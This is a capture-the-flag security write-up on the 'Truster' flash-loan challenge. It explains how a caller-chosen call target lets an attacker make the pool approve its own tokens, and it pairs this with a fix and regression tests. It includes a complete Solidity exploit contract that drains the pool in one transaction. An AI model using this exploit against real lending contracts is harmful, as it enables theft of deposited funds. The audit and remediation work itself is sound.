# Truster — Security Audit and Complete Solution

## Executive summary

The Truster lender exposes a flash-loan function that accepts a caller-controlled `target` and calldata `data`, then executes `target.functionCall(data)` from the pool. The pool has a 1,000,000 DVT balance, so this call inherits the pool's authority over its token holdings. An attacker selects the DVT contract as the target and encodes `approve(attacker, 1_000_000e18)` as the payload. The token consequently records an allowance owned by the pool.

No loan principal is needed. After the approval, the attacker contract uses `transferFrom(pool, recovery, 1_000_000e18)` to drain the pool. The helper runs both operations in its constructor, making deployment the player's single transaction. The remediation removes the arbitrary-call capability and uses the typed ERC-3156 `onFlashLoan` callback instead.

## Assessment details

| Field | Value |
| --- | --- |
| Challenge | Truster |
| Solidity | `0.8.25` |
| Framework | Foundry |
| Assets at risk | 1,000,000 DVT |
| Exploit transactions | 1 |
| Overall severity | Critical |

## Scope

### Vulnerable implementation

- [`TrusterLenderPool.sol`](../../src/truster/TrusterLenderPool.sol)
- [`Truster.t.sol`](../../test/truster/Truster.t.sol) — complete exploit

### Remediation

- [`TrusterLenderPool.sol`](<../../src/truster - fixed/TrusterLenderPool.sol>) — typed ERC-3156 lender
- [`TrusterFixed.t.sol`](../../test/truster/TrusterFixed.t.sol) — remediation regression suite

## System model

The pool holds 1,000,000 DVT and offers zero-fee flash loans. The original API takes four caller-controlled values:

```solidity
flashLoan(uint256 amount, address borrower, address target, bytes calldata data)
```

It transfers `amount` to `borrower`, executes `target.functionCall(data)`, then checks that the pool balance did not fall below its pre-loan balance. The balance check protects the loan principal; it does not constrain what the arbitrary call can authorize for a later operation.

## Finding

### TR-01 — Arbitrary external call grants the pool's authority to an attacker

**Severity:** Critical  
**Impact:** Complete loss of the pool's 1,000,000 DVT balance

The vulnerable line is:

```solidity
target.functionCall(data);
```

`Address.functionCall` is a safer wrapper around a low-level call in the sense that it checks that the target is a contract and bubbles revert data. It does not make the target or calldata safe. During the call, `msg.sender` at the target is `TrusterLenderPool`.

The attacker supplies the DVT token as `target` and encodes an ERC-20 approval as `data`:

```solidity
abi.encodeWithSignature("approve(address,uint256)", address(attacker), TOKENS_IN_POOL)
```

The DVT contract therefore interprets the call as:

```text
allowance[pool][attacker] = 1,000,000 DVT
```

The `amount` argument can be zero, so the pool's balance is unchanged when its repayment check runs. The approval persists after the flash-loan call returns and enables the final `transferFrom`.

`nonReentrant` does not mitigate this issue: the attack is not reentrancy. It is an authorization bug caused by executing attacker-selected code with the pool as caller.

## Complete exploit

The player deploys this helper contract. Its constructor performs the whole attack atomically:

```solidity
contract TrusterAttack {
    constructor(TrusterLenderPool pool, DamnValuableToken token, address recovery, uint256 amount) {
        bytes memory data = abi.encodeWithSignature("approve(address,uint256)", address(this), amount);

        pool.flashLoan(0, address(this), address(token), data);
        token.transferFrom(address(pool), recovery, amount);
    }
}
```

The test deploys it under the player prank:

```solidity
new TrusterAttack(pool, token, recovery, TOKENS_IN_POOL);
```

The full executable proof of concept is in [`Truster.t.sol`](../../test/truster/Truster.t.sol).

## Attack sequence

| Step | Caller | Action | Result |
| --- | --- | --- | --- |
| 1 | Player | Deploys `TrusterAttack` | Constructor starts in the player's transaction. |
| 2 | Attack contract | Requests a zero-amount loan | No DVT principal leaves the pool. |
| 3 | Pool | Calls DVT `approve` with pool authority | Attack contract receives a 1,000,000 DVT allowance. |
| 4 | Attack contract | Calls `transferFrom(pool, recovery, amount)` | Recovery receives all DVT. |

## Remediation design

The hardened pool replaces the arbitrary target/data pair with the ERC-3156 callback interface:

```solidity
function flashLoan(IERC3156FlashBorrower receiver, address asset, uint256 amount, bytes calldata data)
    external
    returns (bool);
```

After transferring the loan, the pool calls only this known function on the receiver:

```solidity
receiver.onFlashLoan(msg.sender, asset, amount, 0, data);
```

The borrower may still receive arbitrary `data` to drive its own loan logic, but that data is not executed by the pool. The pool verifies the callback's ERC-3156 success value, pulls repayment with `transferFrom`, and confirms its balance was restored.

This is stronger than a selector allowlist. A selector allowlist must keep a correct policy for every target and every permitted argument; a typed callback removes the arbitrary execution capability entirely.

## Verification

Run the original exploit:

```bash
forge test --match-path 'test/truster/Truster.t.sol' -vv
```

Run the remediation suite:

```bash
forge test --match-path 'test/truster/TrusterFixed.t.sol' -vv
```

The fixed tests cover:

| Test | Security property |
| --- | --- |
| `test_standardFlashLoanCallsBorrowerAndIsRepaid` | A compliant borrower receives the callback and the pool is repaid. |
| `test_originalApprovalPayloadCannotApprovePoolTokens` | The former `approve` payload is delivered as inert borrower data and cannot set a pool allowance. |
| `test_flashLoanRevertsWhenBorrowerDoesNotRepay` | A callback cannot keep loan principal without repayment. |
| `test_unsupportedTokenIsRejected` | The lender accepts only its configured DVT asset. |

## Conclusion

The flaw is not that `Address.functionCall` is unsafe by itself; the flaw is assigning an untrusted caller control over both the call target and calldata while the pool supplies the caller authority. Restricting the interaction to a typed borrower callback preserves flash-loan functionality and removes the capability that enabled the drain.

[← Back to the challenge index](../../README.md)
